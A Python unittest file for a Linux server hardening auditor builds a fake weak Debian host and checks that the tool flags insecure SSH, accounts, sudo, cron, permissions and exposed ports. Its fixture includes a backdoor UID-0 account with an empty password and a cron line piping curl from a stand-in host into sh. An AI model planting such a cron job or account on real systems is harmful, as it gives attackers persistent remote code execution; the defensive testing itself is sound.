"""Tests for Tito Hardening. Run with: python3 -m unittest discover -s tests"""

import json
import os
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

import hardening  # noqa: E402


def write(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(text)
    os.chmod(path, mode)


def build_target(base, weak=True):
    """A small fake filesystem that looks like a Debian server."""
    write(os.path.join(base, "etc/os-release"), 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\n')
    write(os.path.join(base, "proc/sys/kernel/osrelease"), "6.1.0-18-amd64\n")

    sshd = [
        "Port 22",
        "PermitRootLogin %s" % ("yes" if weak else "no"),
        "PasswordAuthentication %s" % ("yes" if weak else "no"),
        "PermitEmptyPasswords no",
        "MaxAuthTries 6",
        "X11Forwarding yes",
        "Include /etc/ssh/sshd_config.d/*.conf",
        "PermitRootLogin no",
    ]
    write(os.path.join(base, "etc/ssh/sshd_config"), "\n".join(sshd) + "\n")
    write(os.path.join(base, "etc/ssh/sshd_config.d/50-cloud.conf"), "ClientAliveInterval 0\n")

    passwd = [
        "root:x:0:0:root:/root:/bin/bash",
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
        "sync:x:4:65534:sync:/bin:/bin/sync",
        "backdoor:x:0:0:backdoor:/root:/bin/bash" if weak else "deploy:x:1000:1000:deploy:/home/deploy:/bin/bash",
        "deploy:x:1000:1000:deploy:/home/deploy:/bin/bash",
        "svc:x:999:999:service:/var/lib/svc:/usr/sbin/nologin",
    ]
    write(os.path.join(base, "etc/passwd"), "\n".join(passwd) + "\n")

    shadow = [
        "root:$6$hash:19000:0:99999:7:::",
        "daemon:*:19000:0:99999:7:::",
        "sync:*:19000:0:99999:7:::",
        ("backdoor::19000:0:99999:7:::" if weak else "deploy:$6$hash2:19000:0:365:7:30::"),
        "deploy:$6$hash2:19000:0:365:7:30::",
        "svc:!:19000:0:99999:7:::",
    ]
    write(os.path.join(base, "etc/shadow"), "\n".join(shadow) + "\n", 0o640)
    write(os.path.join(base, "etc/group"), "root:x:0:\nsudo:x:27:deploy\n", 0o644)
    write(os.path.join(base, "etc/gshadow"), "root:*::\n", 0o640)
    write(os.path.join(base, "etc/login.defs"), "PASS_MAX_DAYS\t99999\nPASS_MIN_LEN\t5\n")
    write(os.path.join(base, "etc/sudoers"),
          "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n"
          + ("backup ALL=(ALL) NOPASSWD: /usr/bin/rsync\n" if weak else ""), 0o440)
    write(os.path.join(base, "etc/crontab"), "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", 0o644)
    if weak:
        write(os.path.join(base, "etc/cron.d/backdoor"), "* * * * * root curl http://example.invalid | sh\n", 0o666)
    os.makedirs(os.path.join(base, "root"), exist_ok=True)
    os.chmod(os.path.join(base, "root"), 0o755 if weak else 0o700)

    tcp = [
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
        "   0: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 100 1",
        "   1: %s:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 200 1"
        % ("00000000" if weak else "0100007F"),
        "   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 300 1",
    ]
    write(os.path.join(base, "proc/net/tcp"), "\n".join(tcp) + "\n")
    write(os.path.join(base, "proc/net/tcp6"), "  sl  local_address rem_address   st\n")
    write(os.path.join(base, "proc/sys/kernel/randomize_va_space"), "2\n")
    write(os.path.join(base, "proc/sys/kernel/dmesg_restrict"), "0\n")
    write(os.path.join(base, "proc/sys/kernel/kptr_restrict"), "0\n")
    for key, value in (
        ("net/ipv4/conf/all/rp_filter", "1"),
        ("net/ipv4/conf/all/accept_redirects", "1"),
        ("net/ipv4/conf/all/send_redirects", "0"),
        ("net/ipv4/conf/all/accept_source_route", "0"),
        ("net/ipv4/tcp_syncookies", "1"),
        ("net/ipv4/ip_forward", "0"),
    ):
        write(os.path.join(base, "proc/sys", key), value + "\n")
    for key in ("hardlinks", "symlinks"):
        write(os.path.join(base, "proc/sys/fs/protected_" + key), "0\n")
    write(os.path.join(base, "var/log/auth.log"), "log line\n")
    os.makedirs(os.path.join(base, "var/log/journal"), exist_ok=True)
    os.makedirs(os.path.join(base, "var/lib/dpkg"), exist_ok=True)
    write(os.path.join(base, "var/lib/dpkg/status"),
          "Package: openssh-server\nStatus: install ok installed\n\nPackage: telnetd\nStatus: install ok installed\n\n")
    if weak:
        os.makedirs(os.path.join(base, "tmp"), exist_ok=True)
        evil = os.path.join(base, "tmp/evil")
        with open(evil, "wb") as handle:
            handle.write(b"\x7fELF")
        os.chmod(evil, 0o4755)
    return base


class SshdConfigTests(unittest.TestCase):
    def test_first_value_wins_and_include_is_read(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            host = hardening.Host(tmp)
            config = hardening.parse_sshd_config(host)
            self.assertEqual(hardening.first(config, "permitrootlogin"), "yes")
            self.assertEqual(hardening.first(config, "clientaliveinterval"), "0")

    def test_weak_config_fails_root_login(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            checks = {check.id: check for check in hardening.check_ssh(hardening.Host(tmp))}
            self.assertEqual(checks["ssh.permit_root_login"].status, hardening.FAIL)
            self.assertEqual(checks["ssh.password_authentication"].status, hardening.WARN)

    def test_strong_config_passes_root_login(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp, weak=False)
            checks = {check.id: check for check in hardening.check_ssh(hardening.Host(tmp))}
            self.assertEqual(checks["ssh.permit_root_login"].status, hardening.PASS)
            self.assertEqual(checks["ssh.password_authentication"].status, hardening.PASS)


class AccountTests(unittest.TestCase):
    def test_second_uid_zero_and_empty_password(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            checks = {check.id: check for check in hardening.check_accounts(hardening.Host(tmp))}
            self.assertEqual(checks["acct.uid_zero"].status, hardening.FAIL)
            self.assertEqual(checks["acct.empty_passwords"].status, hardening.FAIL)
            self.assertEqual(checks["acct.password_aging"].status, hardening.WARN)

    def test_clean_accounts(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp, weak=False)
            checks = {check.id: check for check in hardening.check_accounts(hardening.Host(tmp))}
            self.assertEqual(checks["acct.uid_zero"].status, hardening.PASS)
            self.assertEqual(checks["acct.empty_passwords"].status, hardening.PASS)
            self.assertEqual(checks["acct.system_shells"].status, hardening.PASS)


class SudoAndPermissionTests(unittest.TestCase):
    def test_nopasswd_and_wide_grants(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            checks = {check.id: check for check in hardening.check_sudo(hardening.Host(tmp))}
            self.assertEqual(checks["sudo.nopasswd"].status, hardening.WARN)
            self.assertEqual(checks["sudo.permissions"].status, hardening.PASS)

    def test_world_writable_cron_and_suid_in_tmp(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            host = hardening.Host(tmp)
            cron = {check.id: check for check in hardening.check_cron(host)}
            self.assertEqual(cron["cron.world_writable"].status, hardening.FAIL)
            perms = {check.id: check for check in hardening.check_permissions(host)}
            self.assertEqual(perms["perm.suid_in_tmp"].status, hardening.FAIL)
            self.assertEqual(perms["perm.world_writable"].status, hardening.FAIL)
            self.assertEqual(perms["perm.root_home"].status, hardening.WARN)


class NetworkTests(unittest.TestCase):
    def test_exposed_database_is_a_failure(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            checks = {check.id: check for check in hardening.check_network(hardening.Host(tmp))}
            self.assertEqual(checks["net.risky_exposed"].status, hardening.FAIL)
            self.assertIn("3306", " ".join(checks["net.risky_exposed"].evidence))

    def test_loopback_database_is_fine(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp, weak=False)
            checks = {check.id: check for check in hardening.check_network(hardening.Host(tmp))}
            self.assertEqual(checks["net.risky_exposed"].status, hardening.PASS)

    def test_address_decoding(self):
        self.assertEqual(hardening.decode_proc_address("0100007F"), "127.0.0.1")
        self.assertEqual(hardening.decode_proc_address("00000000"), "0.0.0.0")
        self.assertEqual(hardening.decode_proc_address("00000000000000000000000001000000"), "::1")
        self.assertEqual(hardening.decode_proc_address("00000000000000000000000000000000"), "::")


class ScoreTests(unittest.TestCase):
    def test_score_and_grade(self):
        checks = [
            hardening.mk("a", "A", "X", hardening.PASS, 4, ""),
            hardening.mk("b", "B", "X", hardening.WARN, 2, ""),
            hardening.mk("c", "C", "X", hardening.UNKNOWN, 5, ""),
            hardening.mk("d", "D", "X", hardening.INFO, 0, ""),
        ]
        self.assertEqual(hardening.score_checks(checks), 83)
        self.assertEqual(hardening.grade_for(83), "B")
        self.assertEqual(hardening.grade_for(50), "F")

    def test_unknown_checks_are_excluded(self):
        checks = [hardening.mk("a", "A", "X", hardening.PASS, 2, ""),
                  hardening.mk("b", "B", "X", hardening.UNKNOWN, 10, "")]
        self.assertEqual(hardening.score_checks(checks), 100)


class EndToEndTests(unittest.TestCase):
    def test_weak_host_scores_low_and_exits_two(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp)
            report_path = os.path.join(tmp, "report.json")
            markdown_path = os.path.join(tmp, "report.md")
            result = subprocess.run(
                [sys.executable, os.path.join(ROOT, "hardening.py"), "--root", tmp, "--no-commands",
                 "--json", report_path, "--markdown", markdown_path, "--fail-under", "90"],
                capture_output=True, text=True,
            )
            self.assertEqual(result.returncode, 2, result.stderr + result.stdout)
            with open(report_path, encoding="utf-8") as handle:
                report = json.load(handle)
            self.assertLess(report["score"], 90)
            self.assertTrue(report["read_only"])
            statuses = {check["id"]: check["status"] for check in report["checks"]}
            self.assertEqual(statuses["ssh.permit_root_login"], hardening.FAIL)
            self.assertEqual(statuses["acct.uid_zero"], hardening.FAIL)
            self.assertEqual(statuses["net.risky_exposed"], hardening.FAIL)
            with open(markdown_path, encoding="utf-8") as handle:
                self.assertIn("What to fix first", handle.read())

    def test_clean_host_scores_high(self):
        with tempfile.TemporaryDirectory() as tmp:
            build_target(tmp, weak=False)
            result = subprocess.run(
                [sys.executable, os.path.join(ROOT, "hardening.py"), "--root", tmp, "--no-commands", "--only", "ssh",
                 "--only", "accounts", "--only", "network"],
                capture_output=True, text=True,
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("Grade", result.stdout)

    def test_missing_root_is_an_error(self):
        result = subprocess.run(
            [sys.executable, os.path.join(ROOT, "hardening.py"), "--root", "/nonexistent-target"],
            capture_output=True, text=True,
        )
        self.assertEqual(result.returncode, 1)


if __name__ == "__main__":
    unittest.main()
